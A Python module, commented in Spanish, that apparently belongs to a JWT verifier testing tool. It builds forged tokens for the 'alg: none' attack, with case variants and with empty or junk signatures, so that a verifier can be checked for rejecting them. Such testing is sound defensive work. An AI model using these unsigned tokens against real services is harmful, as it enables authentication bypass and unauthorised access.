"""Ataque: algoritmo 'none'.

Un verificador correcto nunca debe aceptar un token cuyo header declara que no
tiene firma. La trampa clasica es que la comprobacion de 'none' sea literal y no
contemple variantes de mayusculas (nOnE, NONE, None), por lo que se prueban
todas. Cada caso lleva el payload del token de ejemplo pero sin firma valida.
"""

from __future__ import annotations

from ..token import encode_segment
from .base import Case, Context, register

_NONE_VARIANTS = ["none", "None", "NONE", "nOnE", "nonE", "NoNe"]


def _unsigned(header: dict, payload_b64: str, sig: str) -> str:
    return f"{encode_segment(header)}.{payload_b64}.{sig}"


@register("alg_none")
def generate(ctx: Context) -> list[Case]:
    cases: list[Case] = []
    payload_b64 = ctx.sample.payload_b64

    for variant in _NONE_VARIANTS:
        header = dict(ctx.sample.header)
        header["alg"] = variant
        # Variante A: sin tercer segmento de firma (firma vacia).
        cases.append(Case(
            category="alg_none",
            name=f"alg_none/empty_sig_{variant}",
            token=_unsigned(header, payload_b64, ""),
            description=f"alg='{variant}' con firma vacia",
        ))
        # Variante B: con una firma basura, por si el verificador exige
        # que el tercer segmento exista pero no revisa el algoritmo.
        cases.append(Case(
            category="alg_none",
            name=f"alg_none/garbage_sig_{variant}",
            token=_unsigned(header, payload_b64, "ZGVhZGJlZWY"),
            description=f"alg='{variant}' con firma basura",
        ))
    return cases
